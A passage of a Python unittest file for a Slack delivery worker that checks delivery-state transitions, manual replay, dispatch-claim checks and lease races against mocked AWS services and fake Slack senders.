"""The Slack delivery worker: one delivery record to one outcome.

ADR-007 makes the worker the only component that reads Slack credentials or
performs Slack HTTP requests. ADR-004 defines the delivery states and their
guarantees. ADR-015 governs rendering, destination pacing, and retry. The
tests exercise the state machine against the same ports that run in
production: an `InMemoryOutboxStore`, a `StaticCredentialReader`, and a fake
`SlackSender` that returns a reviewed `SlackResponse`.

The binding test is `test_a_queued_record_loads_the_embedded_release`: the
worker loads the exact object versions the candidate embeds and verifies
hashes before rendering, so a candidate that carries a real release reference
must round-trip through the active load. The refusal tests hold each
non-Slack path to its documented `WorkerResult`, and the Slack tests hold the
ADR-004 mapping from observed HTTP facts to a delivery state.

`SlackOutcomeTests` supplies status codes and transport errors, never a
verdict. That distinction is load-bearing: the port used to carry a
preselected outcome class, so a test could name the delivery state it wanted
and pass without the worker ever applying ADR-004's rule. The paired case
`test_the_same_transport_error_without_the_proof_is_not_retryable` holds the
error class fixed and flips only `bytes_sent`, which is the fact the retry
decision is allowed to rest on.

These tests drive `InMemoryOutboxStore`. The DynamoDB store implements the
same conditions by hand, and `tests/test_delivery_store.py` holds its worker
transitions against moto so the two cannot drift — the store's conditional
expressions are the contract, and two of them were syntactically invalid
until that file covered them.
"""

import copy
import json
import sys
import unittest
from dataclasses import fields, replace
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import boto3
import yaml
from moto import mock_aws

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from aws_public_change_feed.aws_credentials import SecretsManagerCredentialReader  # noqa: E402
from aws_public_change_feed.credentials import (  # noqa: E402
    BOT_TOKEN,
    WEBHOOK,
    CredentialNotFound,
    CredentialUnavailable,
    SlackCredential,
    StaticCredentialReader,
)
from aws_public_change_feed.dispatch import SendResult, SendStatus, dispatch_due_work  # noqa: E402
from aws_public_change_feed.identity import queue_dispatch_id  # noqa: E402
from aws_public_change_feed.loading import load_active_release  # noqa: E402
from aws_public_change_feed.manual_replay import (  # noqa: E402
    apply_terminal_replay,
    apply_unknown_replay,
    plan_terminal_replay,
    plan_unknown_replay,
)
from aws_public_change_feed.outbox import (  # noqa: E402
    DeliveryRecord,
    FoundPostEntry,
    InMemoryOutboxStore,
    build_delivery_request,
)
from aws_public_change_feed.releases import (  # noqa: E402
    S3ObjectStore,
    promote_pointer,
    publish_objects,
)
from aws_public_change_feed.worker import (  # noqa: E402
    DELIVERY_UNKNOWN,
    FAILED_RETRYABLE,
    FAILED_TERMINAL,
    POSTED,
    InvalidSlackWebhook,
    MessageTooLarge,
    QueueDelivery,
    SlackDestination,
    SlackResponse,
    TransportError,
    UnsafeSourceUrl,
    WorkerResult,
    _classify,
    _destination_for,
    _text_objects,
    process_delivery,
    render_message,
    validate_webhook_url,
)

# The hosts the renderer accepts in a source link, derived from the feed URLs
# in the committed config exactly as `_approved_source_hosts` derives them, so
# the direct `render_message` tests below use the same set the worker builds.
SOURCE_HOSTS = ("aws.amazon.com",)

BUCKET = "release-bucket"
REGION = "us-east-1"
POINTER = "aws-public-change-alerting/active-versions.json"
APPLICATION_VERSION = "sha256:afb17da26e5a527af74f93cb8305ae77e5368bdfd0a52cf6bee9cccfeb948566"
HISTORICAL_APPLICATION_VERSION = "sha256:" + "0" * 64
NOW = datetime(2026, 7, 13, 17, 30, tzinfo=UTC)
LATER = NOW + timedelta(minutes=1)
NOW_TS = int(NOW.timestamp())


def load_json(name):
    with (ROOT / "examples" / name).open(encoding="utf-8") as handle:
        return json.load(handle)


def load_yaml(name):
    with (ROOT / "examples" / name).open(encoding="utf-8") as handle:
        return yaml.safe_load(handle)


BOT_WORKSPACE_ID = "T0ACME"
BOT_CHANNEL_ID = "C0ALERTS"
BOT_TOKEN_SECRET_ID = "aws-public-change-alerting/slack/bot-token"


def bot_mode_inventory(inventory):
    """Turn the committed webhook inventory into its bot-token equivalent.

    Derived from the shipped release rather than hand-built, so the bot-mode
    cases follow the fixture when the example changes. `destination_key` uses
    the workspace/channel pair `scripts/validate_config.py` requires of a
    bot-token route, and `route_id` is unchanged so the committed candidate's
    audience still resolves against this inventory.
    """

    converted = copy.deepcopy(inventory)
    slack = converted["slack"]
    slack["delivery_mode"] = BOT_TOKEN
    slack.pop("approved_webhook_hosts", None)
    slack["workspace_id"] = BOT_WORKSPACE_ID
    slack["bot_token_secret_id"] = BOT_TOKEN_SECRET_ID
    for route in slack["routes"].values():
        route.pop("credential_secret_id", None)
        route["channel_id"] = BOT_CHANNEL_ID
        route["destination_key"] = f"{BOT_WORKSPACE_ID}-{BOT_CHANNEL_ID}".casefold()
    return converted


class FakeSlackSender:
    """A `SlackSender` that returns a fixed response and records its calls."""

    def __init__(self, response: SlackResponse) -> None:
        self._response = response
        self.calls: list[dict[str, Any]] = []

    def post(self, payload, *, credential, destination, timeout_seconds):
        self.calls.append(
            {
                "payload": payload,
                "credential": credential,
                "destination": destination,
                "timeout_seconds": timeout_seconds,
            }
        )
        return self._response


class MutableClock:
    """A test clock that moves only when a test phase moves it."""

    def __init__(self, current: datetime) -> None:
        self.current = current

    def __call__(self) -> datetime:
        return self.current

    def advance(self, seconds: int) -> None:
        self.current += timedelta(seconds=seconds)


class AdvancingSlackSender(FakeSlackSender):
    """Move the test clock while the simulated network request is in flight."""

    def __init__(self, response: SlackResponse, clock: MutableClock, seconds: int) -> None:
        super().__init__(response)
        self._clock = clock
        self._seconds = seconds

    def post(self, payload, *, credential, destination, timeout_seconds):
        self._clock.advance(self._seconds)
        return super().post(
            payload,
            credential=credential,
            destination=destination,
            timeout_seconds=timeout_seconds,
        )


class RaisingSlackSender:
    """A `SlackSender` that raises, exercising the exception handler."""

    def post(self, payload, *, credential, destination, timeout_seconds):
        raise RuntimeError("socket hangup")


class AcceptedQueueSender:
    """The existing dispatcher handoff, with one deterministic queue receipt."""

    def __init__(self) -> None:
        self.calls: list[dict[str, Any]] = []

    def send(self, request, *, queue_url, dispatch_id):
        self.calls.append({"request": request, "queue_url": queue_url, "dispatch_id": dispatch_id})
        return SendResult(SendStatus.ACCEPTED, message_id="manual-replay-message")


class RecordingCredentials(StaticCredentialReader):
    """A reader that can be told to fail on a specific identifier."""

    def __init__(self, credentials, fail_on=None) -> None:
        super().__init__(credentials)
        self._fail_on = fail_on

    def read(self, secret_id):
        if self._fail_on is not None and secret_id == self._fail_on:
            raise CredentialNotFound(f"no credential under {secret_id}")
        return super().read(secret_id)


class AwsCredentialClientError(Exception):
    """A provider error carrying only the AWS code the adapter classifies."""

    def __init__(self, code: str) -> None:
        super().__init__(code)
        self.response = {"Error": {"Code": code, "Message": "provider detail must not survive"}}


class FailingSecretsManager:
    """A Secrets Manager client whose configured AWS code is its only outcome."""

    def __init__(self, code: str) -> None:
        self.code = code
        self.calls: list[dict[str, str]] = []

    def get_secret_value(self, **kwargs: str) -> Any:
        self.calls.append(kwargs)
        raise AwsCredentialClientError(self.code)


class WorkerFixture(unittest.TestCase):
    """Shared setup: a published release, a valid delivery record, and ports."""

    def setUp(self):
        self.mock = mock_aws()
        self.mock.start()
        self.addCleanup(self.mock.stop)
        self.client = boto3.client("s3", region_name=REGION)
        self.client.create_bucket(Bucket=BUCKET)
        self.client.put_bucket_versioning(Bucket=BUCKET, VersioningConfiguration={"Status": "Enabled"})
        self.release_store = S3ObjectStore(self.client, BUCKET)

        with (ROOT / "examples" / "deployment.yaml").open(encoding="utf-8") as handle:
            self.deployment = yaml.safe_load(handle)
        self.config = load_yaml("config.yaml")
        self.inventory = load_json("inventory.json")
        self.committed_candidate = load_json("alert-candidate.json")

        self._publish_release()
        self._build_candidate_and_request()

        self.store = InMemoryOutboxStore()
        self.credentials = RecordingCredentials(
            {self.route["credential_secret_id"]: SlackCredential(WEBHOOK, "https://hooks.slack.com/services/T/B/S")}
        )
        self.sender = FakeSlackSender(self.posted_response())

    def _publish_release(self, config_body=None, inventory_body=None):
        config_body = (ROOT / "examples" / "config.yaml").read_bytes() if config_body is None else config_body
        inventory_body = (
            (ROOT / "examples" / "inventory.json").read_bytes() if inventory_body is None else inventory_body
        )
        artifacts = publish_objects(
            self.release_store,
            config_body=config_body,
            inventory_body=inventory_body,
            config_schema_version=yaml.safe_load(config_body)["version"],
            inventory_schema_version=json.loads(inventory_body)["schema_version"],
            release_prefix=self.deployment["release_prefix"],
            config_filename=self.deployment["config_filename"],
            inventory_filename=self.deployment["inventory_filename"],
        )
        from aws_public_change_feed.releases import ObjectMissing

        try:
            observed = self.release_store.read(POINTER)
        except ObjectMissing:
            observed = None
        stamp = LATER if observed is not None else NOW
        promote_pointer(
            self.release_store,
            pointer_key=POINTER,
            document=json.dumps(artifacts.pointer_document(stamp)).encode(),
            observed=observed,
        )
        self.active = load_active_release(
            self.release_store,
            pointer_key=POINTER,
            application_version=APPLICATION_VERSION,
        )
        self.config = self.active.config
        self.inventory = self.active.inventory

    def _build_candidate_and_request(self):
        self.candidate = copy.deepcopy(self.committed_candidate)
        self.candidate["release"] = copy.deepcopy(self.active.reference)
        self.key = self.candidate["candidate_id"]
        self.route = self.inventory["slack"]["routes"][self.candidate["route_id"]]
        self.destination_key = self.route["destination_key"]
        self.request = build_delivery_request(
            self.candidate,
            self.destination_key,
            NOW,
        )

    def queued_record(self, **overrides) -> DeliveryRecord:
        defaults: dict[str, Any] = {
            "candidate_id": self.key,
            "destination_key": self.destination_key,
            "request": self.request,
            "next_action_at": NOW_TS,
            "status": "queued",
            "state_version": 1,
            "created_at": self.request["created_at"],
        }
        defaults.update(overrides)
        record = DeliveryRecord(**defaults)
        self.store._deliveries[self.key] = record
        return record

    def process(self, **overrides) -> WorkerResult:
        params: dict[str, Any] = {
            "store": self.store,
            "release_store": self.release_store,
            "credentials": self.credentials,
            "sender": self.sender,
            "candidate": self.key,
            "application_version": APPLICATION_VERSION,
            "clock": lambda: NOW,
            "max_delivery_request_bytes": self.config["message_policy"]["max_delivery_request_bytes"],
            "lease_duration_seconds": 30,
            "max_network_attempts": self.inventory["slack"]["rate_control"]["max_network_attempts"],
            "delivery_state_ttl_days": self.config["state_retention"]["delivery_state_ttl_days"],
        }
        params.update(overrides)
        return process_delivery(**params)

    def posted_response(self) -> SlackResponse:
        return SlackResponse(status_code=200, latency_ms=100)

    def record(self):
        loaded = self.store.get_delivery(self.key)
        assert loaded is not None
        return loaded


class ManualReplayWorkerTests(WorkerFixture):
    def dispatch_terminal_replay(self, *, response: SlackResponse) -> tuple[str, int]:
        reserved_attempt = "1" * 32
        max_attempts = self.inventory["slack"]["rate_control"]["max_network_attempts"]
        terminal = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=self.request,
            next_action_at=None,
            status=FAILED_TERMINAL,
            state_version=7,
            created_at=self.request["created_at"],
            dispatch_generation=1,
            last_attempt_id="prior-attempt",
            network_attempt_count=max_attempts,
            slack_response={
                "response_class": "http_503",
                "status_code": 503,
                "bytes_sent": True,
                "latency_ms": 90,
                "attempts_exhausted": True,
            },
            expires_at=NOW_TS + 365 * 86400,
        )
        self.store._deliveries[self.key] = terminal
        replay = plan_terminal_replay(
            terminal,
            expected_state_version=7,
            operator="operator@example.com",
            reason="Approved after restoring Slack service",
            evidence="Synthetic destination preflight succeeded",
            clock=lambda: NOW,
            attempt_id_factory=lambda: reserved_attempt,
        )
        apply_terminal_replay(self.store, replay)
        dispatched = dispatch_due_work(
            self.store,
            AcceptedQueueSender(),
            queue_url="https://sqs.example/terminal-replay.fifo",
            now=NOW,
            max_delivery_request_bytes=self.config["message_policy"]["max_delivery_request_bytes"],
        )
        self.assertEqual(dispatched.accepted, 1)
        self.sender = FakeSlackSender(response)
        queued = self.record()
        result = self.process(
            queue_delivery=QueueDelivery(
                request=self.request,
                message_id=queued.queue_message_id,
                message_group_id=self.destination_key,
                message_deduplication_id=queued.dispatch_id,
            )
        )
        assert result.state is not None
        return result.state, max_attempts

    def test_terminal_replay_can_succeed_with_one_reserved_attempt_beyond_the_budget(self):
        state, max_attempts = self.dispatch_terminal_replay(response=self.posted_response())

        self.assertEqual(state, POSTED)
        resolved = self.record()
        self.assertEqual(resolved.network_attempt_count, max_attempts + 1)
        self.assertEqual(resolved.last_attempt_id, "1" * 32)
        self.assertEqual(resolved.terminal_replay_history[-1].new_attempt_id, "1" * 32)
        self.assertIsNone(resolved.next_attempt_id)

    def test_terminal_replay_retryable_result_returns_to_terminal_without_resetting_budget(self):
        state, max_attempts = self.dispatch_terminal_replay(response=SlackResponse(status_code=503, latency_ms=90))

        self.assertEqual(state, FAILED_TERMINAL)
        resolved = self.record()
        self.assertEqual(resolved.network_attempt_count, max_attempts + 1)
        self.assertEqual(resolved.last_attempt_id, "1" * 32)
        self.assertEqual(resolved.terminal_replay_history[-1].new_attempt_id, "1" * 32)
        self.assertIsNone(resolved.next_attempt_id)
        assert resolved.slack_response is not None
        self.assertIs(resolved.slack_response["attempts_exhausted"], True)

    def test_replay_uses_the_reserved_attempt_before_the_next_slack_call(self):
        prior_attempt = "prior-attempt"
        reserved_attempt = "1" * 32
        unknown = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=self.request,
            next_action_at=None,
            status=DELIVERY_UNKNOWN,
            state_version=7,
            created_at=self.request["created_at"],
            dispatch_generation=1,
            last_attempt_id=prior_attempt,
            network_attempt_count=1,
            slack_response={"response_class": "transport_timeout", "bytes_sent": True},
        )
        self.store._deliveries[self.key] = unknown
        replay_plan = plan_unknown_replay(
            unknown,
            expected_state_version=7,
            operator="operator@example.com",
            reason="Approved after Slack inspection",
            evidence="No matching post in the destination search window",
            clock=lambda: NOW,
            attempt_id_factory=lambda: reserved_attempt,
        )
        apply_unknown_replay(self.store, replay_plan)

        queue_sender = AcceptedQueueSender()
        dispatched = dispatch_due_work(
            self.store,
            queue_sender,
            queue_url="https://sqs.example/manual-replay.fifo",
            now=NOW,
            max_delivery_request_bytes=self.config["message_policy"]["max_delivery_request_bytes"],
        )
        self.assertEqual(dispatched.accepted, 1)
        queued = self.record()
        self.assertEqual(queued.status, "queued")
        self.assertEqual(queued.next_attempt_id, reserved_attempt)

        outer = self

        class InspectingSender(FakeSlackSender):
            claimed: DeliveryRecord | None = None

            def post(self, payload, *, credential, destination, timeout_seconds):
                self.claimed = outer.record()
                return super().post(
                    payload,
                    credential=credential,
                    destination=destination,
                    timeout_seconds=timeout_seconds,
                )

        sender = InspectingSender(self.posted_response())
        self.sender = sender
        result = self.process(
            queue_delivery=QueueDelivery(
                request=self.request,
                message_id="manual-replay-message",
                message_group_id=self.destination_key,
                message_deduplication_id=queued.dispatch_id,
            )
        )

        self.assertEqual(result.state, POSTED)
        assert sender.claimed is not None
        self.assertEqual(sender.claimed.status, "sending")
        self.assertEqual(sender.claimed.attempt_id, reserved_attempt)
        self.assertIsNone(sender.claimed.next_attempt_id)
        resolved = self.record()
        self.assertEqual(resolved.last_attempt_id, reserved_attempt)
        self.assertEqual(resolved.manual_replay_history[-1].prior_attempt_id, prior_attempt)
        self.assertEqual(resolved.manual_replay_history[-1].new_attempt_id, reserved_attempt)

    def test_replay_reservation_survives_pacing_and_redispatch(self):
        reserved_attempt = "1" * 32
        unknown = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=self.request,
            next_action_at=None,
            status=DELIVERY_UNKNOWN,
            state_version=7,
            created_at=self.request["created_at"],
            dispatch_generation=1,
            last_attempt_id="prior-attempt",
            network_attempt_count=1,
        )
        self.store._deliveries[self.key] = unknown
        replay = plan_unknown_replay(
            unknown,
            expected_state_version=7,
            operator="operator@example.com",
            reason="Approved after Slack inspection",
            evidence="No matching post in the destination search window",
            clock=lambda: NOW,
            attempt_id_factory=lambda: reserved_attempt,
        )
        apply_unknown_replay(self.store, replay)
        dispatch_due_work(
            self.store,
            AcceptedQueueSender(),
            queue_url="https://sqs.example/manual-replay.fifo",
            now=NOW,
            max_delivery_request_bytes=self.config["message_policy"]["max_delivery_request_bytes"],
        )

        retry_time = NOW + timedelta(seconds=60)
        self.assertTrue(
            self.store.update_pace(
                self.destination_key,
                expected_version=None,
                next_allowed_at=int(retry_time.timestamp()),
                last_response_class="http_200",
            )
        )
        queued = self.record()
        paced = self.process(
            queue_delivery=QueueDelivery(
                request=self.request,
                message_id=queued.queue_message_id,
                message_group_id=self.destination_key,
                message_deduplication_id=queued.dispatch_id,
            )
        )

        self.assertEqual(paced.state, FAILED_RETRYABLE)
        self.assertFalse(paced.performed_network_call)
        self.assertEqual(self.sender.calls, [])
        deferred = self.record()
        self.assertEqual(deferred.status, FAILED_RETRYABLE)
        self.assertEqual(deferred.next_attempt_id, reserved_attempt)
        self.assertEqual(deferred.manual_replay_history[-1].new_attempt_id, reserved_attempt)

        dispatched = dispatch_due_work(
            self.store,
            AcceptedQueueSender(),
            queue_url="https://sqs.example/manual-replay.fifo",
            now=retry_time,
            max_delivery_request_bytes=self.config["message_policy"]["max_delivery_request_bytes"],
        )
        self.assertEqual(dispatched.accepted, 1)
        redispatched = self.record()
        self.assertEqual(redispatched.status, "queued")
        self.assertEqual(redispatched.next_attempt_id, reserved_attempt)

        outer = self

        class InspectingSender(FakeSlackSender):
            claimed: DeliveryRecord | None = None

            def post(self, payload, *, credential, destination, timeout_seconds):
                self.claimed = outer.record()
                return super().post(
                    payload,
                    credential=credential,
                    destination=destination,
                    timeout_seconds=timeout_seconds,
                )

        sender = InspectingSender(self.posted_response())
        self.sender = sender
        posted = self.process(
            clock=lambda: retry_time,
            queue_delivery=QueueDelivery(
                request=self.request,
                message_id=redispatched.queue_message_id,
                message_group_id=self.destination_key,
                message_deduplication_id=redispatched.dispatch_id,
            ),
        )

        self.assertEqual(posted.state, POSTED)
        assert sender.claimed is not None
        self.assertEqual(sender.claimed.status, "sending")
        self.assertEqual(sender.claimed.attempt_id, reserved_attempt)
        self.assertIsNone(sender.claimed.next_attempt_id)
        self.assertEqual(self.record().last_attempt_id, reserved_attempt)

    def test_a_claim_race_preserves_the_reservation_and_makes_no_slack_call(self):
        reserved_attempt = "1" * 32
        unknown = DeliveryRecord(
            candidate_id=self.key,
            destination_key=self.destination_key,
            request=self.request,
            next_action_at=None,
            status=DELIVERY_UNKNOWN,
            state_version=7,
            created_at=self.request["created_at"],
            last_attempt_id="prior-attempt",
        )
        self.store._deliveries[self.key] = unknown
        replay = plan_unknown_replay(
            unknown,
            expected_state_version=7,
            operator="operator@example.com",
            reason="Approved after Slack inspection",
            evidence="No matching post in the destination search window",
            clock=lambda: NOW,
            attempt_id_factory=lambda: reserved_attempt,
        )
        apply_unknown_replay(self.store, replay)
        dispatch_due_work(
            self.store,
            AcceptedQueueSender(),
            queue_url="https://sqs.example/manual-replay.fifo",
            now=NOW,
            max_delivery_request_bytes=self.config["message_policy"]["max_delivery_request_bytes"],
        )
        queued = self.record()
        original_claim = self.store.claim_sending

        def lose_to_newer_version(*args, **kwargs):
            current = self.record()
            self.store._deliveries[self.key] = replace(current, state_version=current.state_version + 1)
            return original_claim(*args, **kwargs)

        self.store.claim_sending = lose_to_newer_version  # type: ignore[method-assign]
        result = self.process(
            queue_delivery=QueueDelivery(
                request=self.request,
                message_id=queued.queue_message_id,
                message_group_id=self.destination_key,
                message_deduplication_id=queued.dispatch_id,
            )
        )

        self.assertFalse(result.handled)
        self.assertEqual(result.reason, "sending claim lost")
        self.assertEqual(self.sender.calls, [])
        self.assertEqual(self.record().next_attempt_id, reserved_attempt)


class NonSlackPathsTests(WorkerFixture):
    """Every path that must not contact Slack returns the right `WorkerResult`."""

    def test_a_candidate_from_another_application_version_is_unprocessed_before_external_reads(self):
        candidate = copy.deepcopy(self.candidate)
        candidate["release"]["application_version"] = HISTORICAL_APPLICATION_VERSION
        request = build_delivery_request(candidate, self.destination_key, NOW)
        original = self.queued_record(request=request)

        class UnreadableReleaseStore:
            def read(self, *args, **kwargs):
                raise AssertionError("an incompatible application version must not read release objects")

        class UnreadableCredentials:
            def read(self, *args, **kwargs):
                raise AssertionError("an incompatible application version must not read credentials")

        result = self.process(
            application_version=APPLICATION_VERSION,
            release_store=UnreadableReleaseStore(),
            credentials=UnreadableCredentials(),
        )

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "queued")
        self.assertFalse(result.performed_network_call)
        assert result.reason is not None
        self.assertIn("application version mismatch", result.reason)
        self.assertEqual(self.record(), original)
        self.assertEqual(self.sender.calls, [])

    def test_queue_body_group_and_message_id_must_match_the_durable_dispatch(self):
        altered_request = copy.deepcopy(self.request)
        altered_request["created_at"] = LATER.isoformat().replace("+00:00", "Z")
        active_dispatch = queue_dispatch_id(self.request["request_id"], 1)
        stale_dispatch = queue_dispatch_id(self.request["request_id"], 2)
        cases = {
            "body": QueueDelivery(altered_request, "sqs-one", self.destination_key, active_dispatch),
            "group": QueueDelivery(self.request, "sqs-one", "another-destination", active_dispatch),
            "dispatch": QueueDelivery(self.request, "sqs-one", self.destination_key, stale_dispatch),
            "message": QueueDelivery(self.request, "sqs-two", self.destination_key, active_dispatch),
        }

        for label, envelope in cases.items():
            with self.subTest(label=label):
                self.store = InMemoryOutboxStore()
                original = self.queued_record(
                    queue_message_id="sqs-one",
                    dispatch_generation=1,
                    dispatch_id=active_dispatch,
                )
                self.sender = FakeSlackSender(self.posted_response())

                result = self.process(queue_delivery=envelope)

                self.assertFalse(result.handled)
                self.assertEqual(self.store.get_delivery(self.key), original)
                self.assertEqual(self.sender.calls, [])

    def test_an_invalid_running_application_identifier_is_refused_before_store_reads(self):
        class UnreadableStore:
            def get_delivery(self, *args, **kwargs):
                raise AssertionError("an invalid application identifier must not read delivery state")

        with self.assertRaisesRegex(ValueError, "lowercase SHA-256"):
            self.process(store=UnreadableStore(), application_version="1.2.3")

    def test_no_delivery_record_is_handled_without_a_slack_call(self):
        result = self.process()

        self.assertTrue(result.handled)
        self.assertIsNone(result.state)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])

    def test_a_posted_record_is_a_duplicate_and_makes_no_slack_call(self):
        self.queued_record(status=POSTED, next_action_at=None, expires_at=NOW_TS + 365 * 86400)

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, POSTED)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])

    def test_a_found_post_reconciled_record_is_a_duplicate_and_makes_no_slack_call(self):
        prior_attempt = "prior-attempt"
        self.queued_record(
            status=DELIVERY_UNKNOWN,
            next_action_at=None,
            state_version=7,
            last_attempt_id=prior_attempt,
        )
        self.assertTrue(
            self.store.reconcile_found_post(
                self.key,
                expected_state_version=7,
                expected_prior_attempt_id=prior_attempt,
                entry=FoundPostEntry(
                    decided_at="2026-08-11T14:30:00Z",
                    operator="operator@example.com",
                    reason="Closed after finding the Slack post",
                    evidence="Slack search found the posted message",
                    prior_attempt_id=prior_attempt,
                    slack_reference="operator note 42",
                ),
                expires_at=NOW_TS + 365 * 86400,
            )
        )

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, POSTED)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])

    def test_a_terminal_record_is_handled_without_a_slack_call(self):
        self.queued_record(status=FAILED_TERMINAL, next_action_at=None, expires_at=NOW_TS + 365 * 86400)

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, FAILED_TERMINAL)
        self.assertEqual(self.sender.calls, [])

    def test_an_unknown_record_is_handled_without_a_slack_call(self):
        self.queued_record(status=DELIVERY_UNKNOWN, next_action_at=None)

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        self.assertEqual(self.sender.calls, [])

    def test_a_pending_queue_record_is_returned_unprocessed(self):
        self.queued_record(status="pending_queue", next_action_at=NOW_TS)

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "pending_queue")
        self.assertEqual(self.sender.calls, [])

    def test_matching_dispatch_claim_waits_for_the_dispatcher_queued_write(self):
        dispatch_id = queue_dispatch_id(self.request["request_id"], 1)
        for status in ("pending_queue", FAILED_RETRYABLE):
            with self.subTest(status=status):
                self.store = InMemoryOutboxStore()
                self.queued_record(
                    status=status,
                    dispatch_generation=1,
                    dispatch_id=dispatch_id,
                    queue_message_id=None,
                )
                self.sender = FakeSlackSender(self.posted_response())
                pauses: list[float] = []

                def finish_handoff(delay_seconds: float, pause_log: list[float] = pauses) -> None:
                    pause_log.append(delay_seconds)
                    current = self.record()
                    self.store._deliveries[self.key] = replace(
                        current,
                        status="queued",
                        queue_message_id="sqs-one",
                        state_version=current.state_version + 1,
                    )

                result = self.process(
                    queue_delivery=QueueDelivery(
                        self.request,
                        "sqs-one",
                        self.destination_key,
                        dispatch_id,
                    ),
                    dispatch_handoff_recheck_attempts=3,
                    dispatch_handoff_recheck_delay_seconds=0,
                    pause=finish_handoff,
                )

                self.assertEqual(result.state, POSTED)
                self.assertEqual(pauses, [0.0])
                self.assertEqual(len(self.sender.calls), 1)

    def test_matching_dispatch_claim_times_out_after_the_exact_bound(self):
        dispatch_id = queue_dispatch_id(self.request["request_id"], 1)
        original = self.queued_record(
            status="pending_queue",
            dispatch_generation=1,
            dispatch_id=dispatch_id,
            queue_message_id=None,
        )
        pauses: list[float] = []

        result = self.process(
            queue_delivery=QueueDelivery(
                self.request,
                "sqs-one",
                self.destination_key,
                dispatch_id,
            ),
            dispatch_handoff_recheck_attempts=3,
            dispatch_handoff_recheck_delay_seconds=0.25,
            pause=pauses.append,
        )

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "pending_queue")
        self.assertEqual(result.reason_code, "dispatch_handoff_timeout")
        self.assertEqual(pauses, [0.25, 0.25, 0.25])
        self.assertEqual(self.record(), original)
        self.assertEqual(self.sender.calls, [])

    def test_mismatched_dispatch_claim_is_refused_without_waiting(self):
        active_dispatch = queue_dispatch_id(self.request["request_id"], 1)
        original = self.queued_record(
            status="pending_queue",
            dispatch_generation=1,
            dispatch_id=active_dispatch,
            queue_message_id=None,
        )

        def unexpected_pause(delay_seconds: float) -> None:
            raise AssertionError(f"stale dispatch must not wait: {delay_seconds}")

        result = self.process(
            queue_delivery=QueueDelivery(
                self.request,
                "sqs-one",
                self.destination_key,
                queue_dispatch_id(self.request["request_id"], 2),
            ),
            pause=unexpected_pause,
        )

        self.assertFalse(result.handled)
        self.assertEqual(result.reason_code, "queue_dispatch_claim_mismatch")
        self.assertEqual(self.record(), original)
        self.assertEqual(self.sender.calls, [])

    def test_a_sending_record_with_an_active_lease_is_returned_unprocessed(self):
        self.queued_record(
            status="sending",
            next_action_at=NOW_TS + 30,
            attempt_id="a1",
            lease_expires_at=NOW_TS + 30,
        )

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "sending")
        self.assertEqual(self.sender.calls, [])

    def test_a_sending_record_with_an_expired_lease_becomes_delivery_unknown(self):
        self.queued_record(
            status="sending",
            next_action_at=NOW_TS - 10,
            attempt_id="a1",
            lease_expires_at=NOW_TS - 10,
        )

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        self.assertEqual(self.record().status, DELIVERY_UNKNOWN)
        self.assertEqual(self.record().last_attempt_id, "a1")
        self.assertEqual(self.sender.calls, [])

    def test_a_queued_record_not_yet_due_is_returned_unprocessed(self):
        self.queued_record(next_action_at=NOW_TS + 600)

        result = self.process()

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "queued")
        self.assertEqual(self.sender.calls, [])

    def stale_lease_losing_to(
        self, winner_status: str, *, next_action_at: int | None = None, expires_at: int | None = None
    ) -> WorkerResult:
        """A stale lease whose unknown write loses to a real transition.

        The previous version of this test stubbed the write to fail without
        transitioning anything, then asserted the message was acknowledged
        because the record had "already transitioned" — which it had not. The
        assertion passed on a fiction, and it was the fiction that hid the
        defect: the worker reported `delivery_unknown` unconditionally,
        because that is the state it tried to write rather than the state that
        exists. Here the concurrent winner actually writes its outcome.
        """

        self.queued_record(
            status="sending",
            next_action_at=NOW_TS - 10,
            attempt_id="a1",
            lease_expires_at=NOW_TS - 10,
        )
        store = self.store

        def superseded(*args, **kwargs):
            store._deliveries[self.key] = replace(
                store._deliveries[self.key],
                status=winner_status,
                attempt_id=None,
                lease_expires_at=None,
                next_action_at=next_action_at,
                expires_at=expires_at,
            )
            return False

        self.store.record_outcome = superseded  # type: ignore[method-assign]
        return self.process()

    def test_a_stale_lease_losing_to_a_posted_write_reports_posted(self):
        """Not `delivery_unknown`: the message was delivered.

        Reporting the unknown state it failed to write would send an operator
        to inspect Slack for a message Slack already accepted.
        """

        result = self.stale_lease_losing_to(POSTED, expires_at=NOW_TS + 86400)

        self.assertTrue(result.handled)
        self.assertEqual(result.state, POSTED)
        self.assertFalse(result.performed_network_call)
        self.assertEqual(self.sender.calls, [])

    def test_a_stale_lease_losing_to_an_outstanding_record_is_unprocessed(self):
        """A record that went back to `queued` is still work to do."""

        result = self.stale_lease_losing_to("queued", next_action_at=NOW_TS)

        self.assertFalse(result.handled)
        self.assertEqual(result.state, "queued")
        self.assertEqual(self.sender.calls, [])

    def test_a_stale_lease_that_wins_its_write_records_delivery_unknown(self):
        """The uncontested case still behaves as ADR-004 requires."""

        self.queued_record(
            status="sending",
            next_action_at=NOW_TS - 10,
            attempt_id="a1",
            lease_expires_at=NOW_TS - 10,
        )

        result = self.process()

        self.assertTrue(result.handled)
        self.assertEqual(result.state, DELIVERY_UNKNOWN)
        record = self.record()
        self.assertEqual(record.status, DELIVERY_UNKNOWN)
        self.assertIsNone(record.expires_at)
        self.assertEqual(record.last_attempt_id, "a1")


class SlackDestinationTests(unittest.TestCase):
    """The worker-to-sender handoff carries release routing facts, and only those."""

    def test_webhook_destination_carries_only_the_approved_hosts(self):
